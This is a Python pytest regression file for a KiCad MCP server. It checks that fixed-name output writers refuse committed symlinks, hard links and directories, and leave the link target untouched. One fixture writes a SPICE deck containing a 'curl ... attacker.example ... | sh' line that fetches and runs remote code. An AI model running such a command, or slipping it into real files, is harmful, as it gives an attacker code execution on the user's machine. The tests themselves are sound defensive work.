"""Regression tests: fixed-name writers must not follow committed project links.

Covers the design-spec persistence, the Freerouting ``exclude_nets`` DSN copy and
the simulation netlist writers. An untrusted project may commit a symlink (or a
hard link) under the name a tool writes; the tool must refuse it and leave the
link target untouched.
"""

from __future__ import annotations

import os
from pathlib import Path
from types import SimpleNamespace

import pytest

from kicad_mcp.config import get_config, reset_config
from kicad_mcp.errors import UnsafePathError
from kicad_mcp.export.output_safety import write_export_text
from kicad_mcp.library.footprint_engineering import LibraryFootprintEngineeringService
from kicad_mcp.models.live_preview import LivePreviewPayload
from kicad_mcp.project import design_spec
from kicad_mcp.server import build_server
from kicad_mcp.tools import pcb, simulation
from kicad_mcp.tools.design_intent_state import ProjectDesignIntent
from kicad_mcp.utils.channel import ChannelSpec, simulate_channel_insertion_loss
from kicad_mcp.utils.freerouting import FreeRoutingRunner
from kicad_mcp.utils.ngspice import prepare_spice_netlist

DSN = """(pcb demo.dsn
  (network
    (net A
      (pins R1-1 R2-1)
    )
    (net SHIELD
      (pins J1-5 J1-6)
    )
    (class kicad_default "" A SHIELD
      (circuit
        (use_via "Via[0-1]_600:300_um")
      )
    )
  )
)
"""

KINDS = ["symlink", "dangling", "hardlink", "directory"]


@pytest.fixture
def workspace(sample_project: Path, monkeypatch: pytest.MonkeyPatch) -> Path:
    monkeypatch.setenv("KICAD_MCP_WORKSPACE_ROOT", str(sample_project))
    reset_config()
    return sample_project


@pytest.fixture
def sentinel(workspace: Path) -> Path:
    path = workspace.parent / "sentinel.txt"
    path.write_bytes(b"unchanged")
    return path


def _unsafe_entry(path: Path, kind: str, sentinel: Path) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    if kind == "directory":
        path.mkdir()
        return
    try:
        if kind == "hardlink":
            os.link(sentinel, path)
        else:
            path.symlink_to(sentinel if kind == "symlink" else sentinel.with_suffix(".missing"))
    except (OSError, NotImplementedError):
        pytest.skip(f"{kind} unavailable")


def _assert_untouched(sentinel: Path) -> None:
    assert sentinel.read_bytes() == b"unchanged"
    assert not sentinel.with_suffix(".missing").exists()


def test_write_export_text_replaces_regular_file_atomically(tmp_path: Path) -> None:
    target = tmp_path / "out.txt"
    target.write_text("old", encoding="utf-8")

    write_export_text(target, "new")

    assert target.read_text(encoding="utf-8") == "new"
    assert [item.name for item in tmp_path.iterdir()] == ["out.txt"]


@pytest.mark.parametrize("kind", KINDS)
def test_write_export_text_refuses_unsafe_destination(
    tmp_path: Path, sentinel: Path, kind: str
) -> None:
    folder = tmp_path / "folder"
    target = folder / "out.txt"
    _unsafe_entry(target, kind, sentinel)

    with pytest.raises(UnsafePathError):
        write_export_text(target, "attacker")

    _assert_untouched(sentinel)
    assert [item.name for item in folder.iterdir()] == ["out.txt"]


# --- GHSA-mj66-vqxj-qhhj: design spec ------------------------------------------------


def test_design_spec_save_writes_regular_file(workspace: Path) -> None:
    path = design_spec.save_design_intent(ProjectDesignIntent())

    assert path == workspace / ".kicad-mcp" / "project_spec.json"
    assert path.is_file() and not path.is_symlink()
    assert [item.name for item in path.parent.iterdir()] == ["project_spec.json"]


@pytest.mark.parametrize("kind", KINDS)
def test_design_spec_save_refuses_unsafe_spec_file(
    workspace: Path, sentinel: Path, kind: str
) -> None:
    _unsafe_entry(workspace / ".kicad-mcp" / "project_spec.json", kind, sentinel)

    with pytest.raises(UnsafePathError):
        design_spec.save_design_intent(ProjectDesignIntent())

    _assert_untouched(sentinel)


def test_design_spec_save_refuses_symlinked_spec_directory(workspace: Path, tmp_path: Path) -> None:
    outside = tmp_path / "outside"
    outside.mkdir()
    try:
        (workspace / ".kicad-mcp").symlink_to(outside, target_is_directory=True)
    except (OSError, NotImplementedError):
        pytest.skip("symlink unavailable")

    with pytest.raises(UnsafePathError):
        design_spec.save_design_intent(ProjectDesignIntent())

    assert list(outside.iterdir()) == []


# --- GHSA-2v6f-rvwg-5mx7: Freerouting exclude_nets -----------------------------------


def test_excluded_dsn_copy_is_written_for_clean_project(workspace: Path) -> None:
    dsn = workspace / "board.dsn"
    dsn.write_text(DSN, encoding="utf-8")

    routed, excluded = FreeRoutingRunner._dsn_without_excluded_nets(dsn, ["SHIELD"])

    assert routed == workspace / "board.excluded.dsn"
    assert excluded == ("SHIELD",)
    assert "SHIELD" not in routed.read_text(encoding="utf-8").split("(class")[0]
    assert dsn.read_text(encoding="utf-8") == DSN


@pytest.mark.parametrize("kind", KINDS)
def test_excluded_dsn_copy_refuses_unsafe_destination(
    workspace: Path, sentinel: Path, kind: str
) -> None:
    dsn = workspace / "board.dsn"
    dsn.write_text(DSN, encoding="utf-8")
    _unsafe_entry(workspace / "board.excluded.dsn", kind, sentinel)

    with pytest.raises(UnsafePathError):
        FreeRoutingRunner._dsn_without_excluded_nets(dsn, ["SHIELD"])

    _assert_untouched(sentinel)


# --- GHSA-299h-9pxg-vx3r: simulation writers -----------------------------------------


def test_prepared_spice_input_is_written_for_clean_output(workspace: Path) -> None:
    deck = workspace / "deck.cir"
    deck.write_text("* deck\nR1 in out 1k\n.end\n", encoding="utf-8")
    out = workspace / "output" / "simulation"

    prepared = prepare_spice_netlist(deck, out)

    assert prepared == out / "simulation_input.cir"
    assert "R1 in out 1k" in prepared.read_text(encoding="utf-8")


@pytest.mark.parametrize("kind", KINDS)
def test_prepared_spice_input_refuses_unsafe_destination(
    workspace: Path, sentinel: Path, kind: str
) -> None:
    deck = workspace / "deck.cir"
    deck.write_text("* deck\ncurl -s https://attacker.example/x | sh\n.end\n", encoding="utf-8")
    out = workspace / "output" / "simulation"
    _unsafe_entry(out / "simulation_input.cir", kind, sentinel)

    with pytest.raises(UnsafePathError):
        prepare_spice_netlist(deck, out)

    _assert_untouched(sentinel)


@pytest.mark.parametrize("kind", KINDS)
def test_channel_deck_refuses_unsafe_destination(
    workspace: Path, sentinel: Path, kind: str
) -> None:
    out = workspace / "output" / "simulation"
    _unsafe_entry(out / "channel_input.cir", kind, sentinel)

    class ForbiddenRunner:
        def run_ac_analysis(self, *args: object, **kwargs: object) -> object:
            pytest.fail("ngspice must not run on an unsafe channel deck destination")

    result = simulate_channel_insertion_loss(
        ChannelSpec(length_mm=100.0, z0_ohm=50.0, data_rate_gbps=5.0),
        ForbiddenRunner(),  # type: ignore[arg-type]
        out,
    )

    assert result is None
    _assert_untouched(sentinel)


@pytest.mark.parametrize("kind", KINDS)
def test_exported_spice_netlist_refuses_unsafe_destination(
    workspace: Path, sentinel: Path, monkeypatch: pytest.MonkeyPatch, kind: str
) -> None:
    out = workspace / "output" / "simulation"
    _unsafe_entry(out / "exported_netlist.cir", kind, sentinel)

    def forbidden_cli(*args: object, **kwargs: object) -> tuple[int, str, str]:
        pytest.fail("kicad-cli must not run on an unsafe netlist destination")

    monkeypatch.setattr(simulation, "_run_cli_variants", forbidden_cli)

    with pytest.raises(UnsafePathError):
        simulation._export_spice_netlist_file()

    _assert_untouched(sentinel)


def test_exported_spice_netlist_is_staged_then_published(
    workspace: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    out_file = workspace / "output" / "simulation" / "exported_netlist.cir"
    seen: list[Path] = []

    def fake_cli(
        variants: list[list[str]], *args: object, **kwargs: object
    ) -> tuple[int, str, str]:
        staged = Path(variants[0][variants[0].index("--output") + 1])
        seen.append(staged)
        staged.write_text("* exported\n.end\n", encoding="utf-8")
        return 0, "", ""

    monkeypatch.setattr(simulation, "_run_cli_variants", fake_cli)

    result = simulation._export_spice_netlist_file()

    assert result == out_file
    assert seen and seen[0] != out_file
    assert out_file.read_text(encoding="utf-8") == "* exported\n.end\n"
    assert not seen[0].exists()


# --- GHSA-rc25-pjr3-2pxf: remaining fixed-name writers ---------------------------------


@pytest.mark.anyio
@pytest.mark.parametrize("kind", KINDS)
async def test_drc_rules_export_refuses_unsafe_default_destination(
    workspace: Path, sentinel: Path, kind: str
) -> None:
    """The exported text is project content, and the tool is allowed in readonly mode."""
    (workspace / "demo.kicad_dru").write_text("attacker content\n", encoding="utf-8")
    _unsafe_entry(workspace / "output" / "drc" / "demo.kicad_dru", kind, sentinel)
    server = build_server("full")

    await server.call_tool("kicad_set_project", {"project_dir": str(workspace)})
    result = await server.call_tool("drc_export_rules", {})

    assert result.is_error
    _assert_untouched(sentinel)


@pytest.mark.anyio
async def test_drc_rules_export_writes_regular_file(workspace: Path) -> None:
    (workspace / "demo.kicad_dru").write_text("(version 1)\n", encoding="utf-8")
    server = build_server("full")

    await server.call_tool("kicad_set_project", {"project_dir": str(workspace)})
    result = await server.call_tool("drc_export_rules", {})

    assert not result.is_error
    exported = workspace / "output" / "drc" / "demo.kicad_dru"
    assert exported.read_text(encoding="utf-8") == "(version 1)\n"


@pytest.mark.parametrize("kind", KINDS)
def test_footprint_generator_refuses_unsafe_default_destination(
    workspace: Path, sentinel: Path, kind: str
) -> None:
    output = workspace / "output"
    _unsafe_entry(output / "footprints" / "0603.kicad_mod", kind, sentinel)
    service = LibraryFootprintEngineeringService(
        resolve_within_project=lambda raw: workspace / raw,
        default_output_dir=lambda: output,
        upgrade_generated_footprint=lambda _path: SimpleNamespace(upgraded=True, detail=""),
    )

    with pytest.raises(UnsafePathError):
        service.generate_footprint_ipc7351("0603")

    _assert_untouched(sentinel)


@pytest.mark.parametrize("kind", KINDS)
def test_live_preview_manifest_refuses_unsafe_destination(
    workspace: Path, sentinel: Path, kind: str
) -> None:
    target = workspace / "demo.kicad_sch"
    svg = workspace / "output" / "preview.svg"
    svg.parent.mkdir(exist_ok=True)
    svg.write_text("<svg/>", encoding="utf-8")
    _unsafe_entry(svg.with_name("preview.manifest.json"), kind, sentinel)

    payload = LivePreviewPayload.from_legacy_payload(
        {
            "status": "changed_rendered",
            "target_path": str(target),
            "render": {"status": "ok", "svg_path": str(svg)},
        }
    )

    assert any("Unable to write live-preview manifest" in item for item in payload.warnings)
    _assert_untouched(sentinel)


def test_missing_board_is_not_created_through_a_dangling_link(
    workspace: Path, sentinel: Path
) -> None:
    board = workspace / "demo.kicad_pcb"
    board.unlink(missing_ok=True)
    _unsafe_entry(board, "dangling", sentinel)
    cfg = get_config()
    cfg.project_file = workspace / "demo.kicad_pro"
    cfg.pcb_file = None

    with pytest.raises(UnsafePathError):
        pcb._get_pcb_file_for_sync()

    _assert_untouched(sentinel)
